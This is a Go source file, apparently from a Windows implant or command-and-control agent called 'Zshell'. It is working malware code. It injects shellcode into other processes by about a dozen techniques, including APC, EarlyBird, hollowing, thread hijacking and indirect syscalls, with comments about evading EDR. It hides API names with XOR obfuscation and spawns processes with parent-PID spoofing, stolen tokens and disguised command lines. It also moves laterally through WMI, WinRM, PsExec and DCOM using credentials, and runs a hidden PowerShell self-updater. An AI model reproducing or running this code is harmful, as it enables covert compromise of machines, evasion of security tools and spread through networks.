//go:build windows
// +build windows

package main

import (
	"fmt"
	"os/exec"
	"strings"
	"syscall"
	"unsafe"
)

// Windows API DLL handles - shared across all windows platform files
var (
	user32 = syscall.NewLazyDLL("user32.dll")
	gdi32  = syscall.NewLazyDLL("gdi32.dll")
	shcore = syscall.NewLazyDLL("shcore.dll")
	k32    = syscall.NewLazyDLL("kernel32.dll")
)

// Shared GDI / screenshot / screen proc declarations
var (
	procGetDC                  = user32.NewProc("GetDC")
	procReleaseDC              = user32.NewProc("ReleaseDC")
	procGetSystemMetrics       = user32.NewProc("GetSystemMetrics")
	procSetProcessDPIAware     = user32.NewProc("SetProcessDPIAware")
	procSetProcessDpiAwareness = shcore.NewProc("SetProcessDpiAwareness")
	procCreateCompatibleDC     = gdi32.NewProc("CreateCompatibleDC")
	procCreateCompatibleBitmap = gdi32.NewProc("CreateCompatibleBitmap")
	procSelectObject           = gdi32.NewProc("SelectObject")
	procBitBlt                 = gdi32.NewProc("BitBlt")
	procGetDIBits              = gdi32.NewProc("GetDIBits")
	procDeleteDC               = gdi32.NewProc("DeleteDC")
	procDeleteObject           = gdi32.NewProc("DeleteObject")
	procGetDeviceCaps          = gdi32.NewProc("GetDeviceCaps")
	procGetForegroundWindow    = user32.NewProc("GetForegroundWindow")
	procGetWindowTextW         = user32.NewProc("GetWindowTextW")
	procSystemParametersInfoW  = user32.NewProc("SystemParametersInfoW")
)

// Shared process / thread / clipboard proc declarations
var (
	procOutputDebugStringW       = k32.NewProc("OutputDebugStringW")
	procCreateToolhelp32Snapshot = k32.NewProc("CreateToolhelp32Snapshot")
	procProcess32First           = k32.NewProc("Process32FirstW")
	procProcess32Next            = k32.NewProc("Process32NextW")
	procThread32First            = k32.NewProc("Thread32First")
	procThread32Next             = k32.NewProc("Thread32Next")
	procOpenThread               = k32.NewProc("OpenThread")
	procSuspendThread            = k32.NewProc("SuspendThread")
	procResumeThread             = k32.NewProc("ResumeThread")
	procCloseHandle              = k32.NewProc("CloseHandle")
	procSetFileAttributesW       = k32.NewProc("SetFileAttributesW")
	procGetThreadContext         = k32.NewProc("GetThreadContext")
	procSetThreadContext         = k32.NewProc("SetThreadContext")
	procOpenProcess              = k32.NewProc(s(SProcOpenP))
	procTerminateProcess         = k32.NewProc("TerminateProcess")
	procOpenClipboard            = user32.NewProc("OpenClipboard")
	procCloseClipboard           = user32.NewProc("CloseClipboard")
	procGetClipboardData         = user32.NewProc("GetClipboardData")
	procSetClipboardData         = user32.NewProc("SetClipboardData")
	procEmptyClipboard           = user32.NewProc("EmptyClipboard")
	procGlobalLock               = k32.NewProc("GlobalLock")
	procGlobalUnlock             = k32.NewProc("GlobalUnlock")
	procGlobalAlloc              = k32.NewProc("GlobalAlloc")
	procGlobalSize               = k32.NewProc("GlobalSize")
	// The clipboard is UTF-16 on Windows. Reading CF_TEXT (ANSI, the system code
	// page) and treating those bytes as UTF-8 is what turned every Chinese clip
	// into mojibake, so CF_UNICODETEXT is the primary format and ANSI is only a
	// read fallback for apps that publish nothing else.
	procMultiByteToWideChar = k32.NewProc("MultiByteToWideChar")
)

// Process injection proc declarations (obfuscated via strxor)
var (
	procVirtualAllocEx     = k32.NewProc(s(SProcVAllocEx))
	procWriteProcessMemory = k32.NewProc(s(SProcWPMem))
	procCreateRemoteThread = k32.NewProc(s(SProcCRThread))
	procVirtualFreeEx      = k32.NewProc(s(SProcVFreeEx))
	procVirtualProtectEx   = k32.NewProc(s(SProcVPEx))
	procQueueUserAPC       = k32.NewProc(s(SProcQUAPC))
	procGetModuleHandleW   = k32.NewProc(s(SProcGModuleW))
)

// Constants
const (
	smXVirtualScreen  = 76
	smYVirtualScreen  = 77
	smCxVirtualScreen = 78
	smCyVirtualScreen = 79
	smCxScreen        = 0
	smCyScreen        = 1

	SRCCOPY      = 0x00CC0020
	CAPTUREBLT   = 0x40000000
	biRGB        = 0
	dibRGBColors = 0
	LOGPIXELSX   = 88

	th32csSnapProcess       = 0x00000002
	th32csSnapThread        = 0x00000004
	threadSuspendResume     = 0x0002
	processTerminate        = 0x0001
	processQueryInformation = 0x0400
	maxPath                 = 260
	cfText                  = 1
	cfUnicodeText           = 13
	gmemMoveable            = 0x0002
	// cpACP is CP_ACP (the system ANSI code page) for MultiByteToWideChar.
	cpACP = 0

	processCreateThread = 0x0002
	processVMOperation  = 0x0008
	processVMWrite      = 0x0020
	processVMRead       = 0x0010
	processAllAccess    = 0x1F0FFF
	// Memory-allocation protection/state constants (0x04/0x20/0x40/0x1000/
	// 0x2000) are defined once in peloader.go: pageReadwrite,
	// pageExecuteRead, pageExecuteReadwrite, memCommit, memReserve.
)

// Structs
type processEntry32 struct {
	dwSize              uint32
	cntUsage            uint32
	th32ProcessID       uint32
	th32DefaultHeapID   uintptr
	th32ModuleID        uint32
	cntThreads          uint32
	th32ParentProcessID uint32
	pcPriClassBase      int32
	dwFlags             uint32
	szExeFile           [maxPath]uint16
}

type threadEntry32 struct {
	dwSize             uint32
	cntUsage           uint32
	th32ThreadID       uint32
	th32OwnerProcessID uint32
	tpBasePri          int32
	tpDeltaPri         int32
	dwFlags            uint32
}

type bitmapInfoHeader struct {
	biSize          uint32
	biWidth         int32
	biHeight        int32
	biPlanes        uint16
	biBitCount      uint16
	biCompression   uint32
	biSizeImage     uint32
	biXPelsPerMeter int32
	biYPelsPerMeter int32
	biClrUsed       uint32
	biClrImportant  uint32
}

type bitmapInfo struct {
	bmiHeader bitmapInfoHeader
}

type startupInfoExW struct {
	cb              uint32
	lpReserved      *uint16
	lpDesktop       *uint16
	lpTitle         *uint16
	dwX             uint32
	dwY             uint32
	dwXSize         uint32
	dwYSize         uint32
	dwXCountChars   uint32
	dwYCountChars   uint32
	dwFillAttribute uint32
	dwFlags         uint32
	wShowWindow     uint16
	cbReserved2     uint16
	lpReserved2     *byte
	hStdInput       uintptr
	hStdOutput      uintptr
	hStdError       uintptr
	attributeList   uintptr
}

type processInformation struct {
	hProcess    uintptr
	hThread     uintptr
	dwProcessID uint32
	dwThreadID  uint32
}

// allocateRX allocates RW memory in a remote process, writes data, then changes to RX.
func allocateRX(hProcess uintptr, data []byte) (uintptr, error) {
	addr, _, _ := procVirtualAllocEx.Call(
		hProcess, 0,
		uintptr(len(data)),
		uintptr(memCommit|memReserve),
		uintptr(pageReadwrite),
	)
	if addr == 0 {
		return 0, fmt.Errorf("VirtualAllocEx RW failed")
	}
	var written uintptr
	// allocateRX: copy shellcode into remote process RW memory via WriteProcessMemory
	ret, _, _ := procWriteProcessMemory.Call(
		hProcess, addr,
		uintptr(unsafe.Pointer(&data[0])),
		uintptr(len(data)),
		uintptr(unsafe.Pointer(&written)),
	)
	if ret == 0 {
		procVirtualFreeEx.Call(hProcess, addr, 0, 0x8000)
		return 0, fmt.Errorf("WriteProcessMemory failed")
	}
	var oldProtect uint32
	// allocateRX: change RW memory to RX via VirtualProtectEx
	ret, _, _ = procVirtualProtectEx.Call(
		hProcess, addr,
		uintptr(len(data)),
		uintptr(pageExecuteRead),
		uintptr(unsafe.Pointer(&oldProtect)),
	)
	if ret == 0 {
		procVirtualFreeEx.Call(hProcess, addr, 0, 0x8000)
		return 0, fmt.Errorf("VirtualProtectEx RX failed")
	}
	return addr, nil
}

// allocateLocalRX allocates RW memory in this process, writes data, then changes to RX.
func allocateLocalRX(data []byte) (uintptr, error) {
	addr, _, _ := procVirtualAlloc.Call(
		0,
		uintptr(len(data)),
		uintptr(memCommit|memReserve),
		uintptr(pageReadwrite),
	)
	if addr == 0 {
		return 0, fmt.Errorf("VirtualAlloc RW failed")
	}
	// allocateLocalRX: byte-by-byte copy shellcode to local VirtualAlloc'd memory
	bofMemcpy(unsafe.Pointer(addr), unsafe.Pointer(&data[0]), uintptr(len(data)))
	var oldProtect uint32
	// allocateLocalRX: change local RW to RX via VirtualProtect
	ret, _, _ := procVirtualProtect.Call(
		addr,
		uintptr(len(data)),
		uintptr(pageExecuteRead),
		uintptr(unsafe.Pointer(&oldProtect)),
	)
	if ret == 0 {
		procVirtualFree.Call(addr, 0, 0x8000)
		return 0, fmt.Errorf("VirtualProtect RX failed")
	}
	return addr, nil
}

func debugLog(msg string) {
	if Debug {
		p, _ := syscall.UTF16PtrFromString("[Zshell] " + msg)
		procOutputDebugStringW.Call(uintptr(unsafe.Pointer(p)))
	}
}

func logDebug(msg string) {
	debugLog(msg)
}

func logDebugf(format string, args ...interface{}) {
	if Debug {
		p, _ := syscall.UTF16PtrFromString("[Zshell] " + fmt.Sprintf(format, args...))
		procOutputDebugStringW.Call(uintptr(unsafe.Pointer(p)))
	}
}

func applyHideWindow(cmd *exec.Cmd) {
	if cmd != nil {
		cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
	}
}

// newHiddenCmd creates an exec.Cmd for name (with args) that never shows a
// console window. Unlike applyHideWindow it covers the Start() of a child the
// agent itself spawns, which would otherwise flash a window for the trigger
// binaries uac_bypass launches.
func newHiddenCmd(name string, args ...string) *exec.Cmd {
	cmd := exec.Command(name, args...)
	applyHideWindow(cmd)
	return cmd
}

func setShellProcGroup(cmd *exec.Cmd) {}

func killShellProcGroup(cmd *exec.Cmd) {
	if cmd != nil && cmd.Process != nil {
		_ = cmd.Process.Kill()
	}
}

func injectProcess(pid uint32, shellcode []byte, tech string) error {
	if len(shellcode) == 0 {
		return fmt.Errorf("empty shellcode")
	}
	tech = strings.ToLower(strings.TrimSpace(tech))
	if tech == "" {
		// Default to a quieter path than the loud, hook-happy
		// CreateRemoteThread. NtCreateThreadEx (via indirect syscall when
		// available) is less frequently instrumented by EDRs.
		tech = "ntcreatethreadex"
		if useIndirectSyscall {
			tech = "ntcreatethreadex_indirect"
		}
	}

	da := uint32(processCreateThread | processVMOperation | processVMWrite | processVMRead | processQueryInformation)
	hProc, _, _ := procOpenProcess.Call(uintptr(da), 0, uintptr(pid))
	if hProc == 0 {
		hProc, _, _ = procOpenProcess.Call(uintptr(processAllAccess), 0, uintptr(pid))
	}
	if hProc == 0 {
		return fmt.Errorf("OpenProcess failed for pid %d (check privs)", pid)
	}
	defer procCloseHandle.Call(hProc)

	switch tech {
	case "createremotethread", "crt", "remote":
		return doCreateRemoteThread(hProc, shellcode)
	case "apc", "queueapc":
		return doQueueUserAPC(hProc, pid, shellcode)
	case "earlybird":
		return doEarlyBird(hProc, pid, shellcode)
	case "ntcreatethreadex", "ntct", "nt":
		return doNtCreateThreadEx(hProc, shellcode)
	case "ntcreatethreadex_indirect", "ntcti", "nti":
		return doNtCreateThreadExIndirect(hProc, shellcode)
	case "threadless", "tl":
		return doThreadlessInject(hProc, pid, shellcode)
	case "syscall", "hellsgate", "direct":
		return doSyscallInject(hProc, shellcode)
	case "indirect":
		return doNtCreateThreadExIndirect(hProc, shellcode)
	case "hollow":
		// The session's spawnto wins; otherwise a per-call random benign host
		// (rundll32/dllhost/svchost/explorer) with fallback through the pool.
		if _, err := hollowProcessRandomHost(shellcode); err != nil {
			return err
		}
		return nil
	case "hijack":
		return hijackThread(pid, shellcode)
	case "atom":
		return atomBombingInject(pid, shellcode)
	case "txf":
		return transactedHollow(shellcode)
	case "stomp":
		return moduleStompInject(pid, shellcode)
	default:
		return doCreateRemoteThread(hProc, shellcode)
	}
}

func spawnProcess(targetExe string, shellcode []byte, technique string) string {
	if len(shellcode) == 0 {
		return "empty shellcode"
	}
	targetExe = spawnImageFor(targetExe, "rundll32.exe")

	exePath := targetExe
	if !strings.Contains(targetExe, "\\") {
		envStr, _ := syscall.UTF16PtrFromString("%windir%\\system32\\" + targetExe)
		var buf [260]uint16
		procExpandEnvironmentStringsW.Call(
			uintptr(unsafe.Pointer(envStr)),
			uintptr(unsafe.Pointer(&buf[0])),
			uintptr(len(buf)),
		)
		exePath = syscall.UTF16ToString(buf[:])
		if exePath == "" {
			exePath = "C:\\Windows\\system32\\" + targetExe
		}
	}

	var hProc uintptr
	var hThread uintptr
	var dwPID uint32 = 0
	var pi processInformation

	if ppidSpoofEnabled {
		parentPID := findPidByName(ppidSpoofParent)
		if parentPID != 0 {
			var err error
			hProc, hThread, dwPID, err = createProcessWithPPIDSpoof(exePath, "", parentPID)
			if err != nil {
				if Debug {
					fmt.Printf("[!] PPID spoof failed (%v), falling back to normal CreateProcess\n", err)
				}
			}
		} else if Debug {
			fmt.Printf("[!] %s not found, skipping PPID spoof\n", ppidSpoofParent)
		}
	}

	// If a stolen/made token is active, spawn the child under that token so the
	// impersonated identity propagates to the new process (not just this thread).
	if hProc == 0 && activeTokenHandle != 0 {
		if hp, ht, p, err := spawnUnderToken(exePath, "", true); err == nil {
			hProc, hThread, dwPID = hp, ht, p
		} else if Debug {
			fmt.Printf("[!] spawn under token failed (%v), falling back\n", err)
		}
	}

	if hProc == 0 {
		exePathPtr, _ := syscall.UTF16PtrFromString(exePath)

		var si startupInfoExW
		si.cb = uint32(unsafe.Sizeof(si))
		si.dwFlags = 0x00000001
		si.wShowWindow = 0

		ret, _, _ := procCreateProcessW.Call(
			uintptr(unsafe.Pointer(exePathPtr)),
			0, 0, 0, 0,
			uintptr(createSuspended),
			0, 0,
			uintptr(unsafe.Pointer(&si)),
			uintptr(unsafe.Pointer(&pi)),
		)
		if ret == 0 {
			return fmt.Sprintf("CreateProcessW failed for %s", exePath)
		}
		hProc = pi.hProcess
		hThread = pi.hThread
		dwPID = pi.dwProcessID
	}

	addr, err := allocateRX(hProc, shellcode)
	if err != nil {
		procTerminateProcess.Call(hProc, 1)
		procCloseHandle.Call(hProc)
		procCloseHandle.Call(hThread)
		return fmt.Sprintf("allocateRX failed: %v", err)
	}

	tech := strings.ToLower(strings.TrimSpace(technique))
	switch {
	case tech == "queueuserapc" || tech == "apc":
		ret3, _, _ := procQueueUserAPC.Call(addr, hThread, 0)
		if ret3 == 0 {
			procVirtualFreeEx.Call(hProc, addr, uintptr(len(shellcode)), 0x8000)
			procTerminateProcess.Call(hProc, 1)
			procCloseHandle.Call(hProc)
			procCloseHandle.Call(hThread)
			return "QueueUserAPC failed"
		}
	case tech == "createremotethread" || tech == "crt" || tech == "remote":
		thread, _, _ := procCreateRemoteThread.Call(hProc, 0, 0, addr, 0, 0, 0)
		if thread == 0 {
			procVirtualFreeEx.Call(hProc, addr, uintptr(len(shellcode)), 0x8000)
			procTerminateProcess.Call(hProc, 1)
			procCloseHandle.Call(hProc)
			procCloseHandle.Call(hThread)
			return "CreateRemoteThread failed"
		}
		procCloseHandle.Call(thread)
	default:
		// Default: EarlyBird APC into the suspended thread is stealthier than
		// CreateRemoteThread. Fall back to CRT when no thread handle exists.
		if hThread != 0 {
			ret3, _, _ := procQueueUserAPC.Call(addr, hThread, 0)
			if ret3 == 0 {
				procVirtualFreeEx.Call(hProc, addr, uintptr(len(shellcode)), 0x8000)
				procTerminateProcess.Call(hProc, 1)
				procCloseHandle.Call(hProc)
				procCloseHandle.Call(hThread)
				return "QueueUserAPC failed"
			}
		} else {
			thread, _, _ := procCreateRemoteThread.Call(hProc, 0, 0, addr, 0, 0, 0)
			if thread == 0 {
				procVirtualFreeEx.Call(hProc, addr, uintptr(len(shellcode)), 0x8000)
				procTerminateProcess.Call(hProc, 1)
				procCloseHandle.Call(hProc)
				procCloseHandle.Call(hThread)
				return "CreateRemoteThread failed"
			}
			procCloseHandle.Call(thread)
		}
	}

	// Propagate BlockDLLs hardening into the suspended child before it starts
	// loading modules (only takes effect when the EDR strategy enables it).
	if pebBlockDLLs {
		applyBlockDLLsToChild(hProc)
	}

	// argue: rewrite the command line the suspended child exposes. This must
	// happen before ResumeThread — after it, the child owns the PEB and a
	// concurrent write can be torn. A failure is never silent: an operator who
	// set argue must know it did not apply, so it reaches the task result.
	argueNote := ""
	if disguise := currentArgue(); disguise != "" {
		if err := argueChildCommandLine(hProc, disguise); err != nil {
			argueNote = fmt.Sprintf(" (argue NOT applied: %v)", err)
		}
	}

	procResumeThread.Call(hThread)
	procCloseHandle.Call(hThread)
	procCloseHandle.Call(hProc)

	return fmt.Sprintf("spawned pid %d%s", dwPID, argueNote)
}

func lateralMove(spec string) (string, error) {
	parts := strings.SplitN(spec, "|", 5)
	if len(parts) < 3 {
		return "", fmt.Errorf("format: type|target|user|pass|cmd (user/pass optional for some)")
	}
	typ := strings.ToLower(strings.TrimSpace(parts[0]))
	target := strings.TrimSpace(parts[1])
	user := ""
	pass := ""
	cmd := ""
	if len(parts) > 2 {
		user = strings.TrimSpace(parts[2])
	}
	if len(parts) > 3 {
		pass = strings.TrimSpace(parts[3])
	}
	if len(parts) > 4 {
		cmd = strings.TrimSpace(parts[4])
	}
	if cmd == "" {
		cmd = "whoami"
	}

	switch typ {
	case "wmi", "wmiexec":
		return lateralWMI(target, user, pass, cmd)
	case "winrm", "psremoting":
		return lateralWinRM(target, user, pass, cmd)
	case "psexec", "smbexec", "psexec-like":
		return lateralPsexec(target, user, pass, cmd)
	case "dcom":
		return lateralDCOM(target, user, pass, cmd)
	default:
		return lateralWMI(target, user, pass, cmd)
	}
}

func selfUpdateWindows(exe, tmpPath string) string {
	cmd := exec.Command("powershell.exe", "-NoProfile", "-WindowStyle", "Hidden", "-Command", buildWindowsUpdateScript(exe, tmpPath))
	applyHideWindow(cmd)
	if err := cmd.Start(); err != nil {
		return "failed to start updater: " + err.Error()
	}
	scheduleUpdateExit()
	return "self-update: verified binary staged; supervisor will replace, health-check and roll back on failure"
}

func selfUpdateLinux(exe, tmpPath string) string {
	return ""
}

func selfUpdateDarwin(exe, tmpPath string) string {
	return ""
}
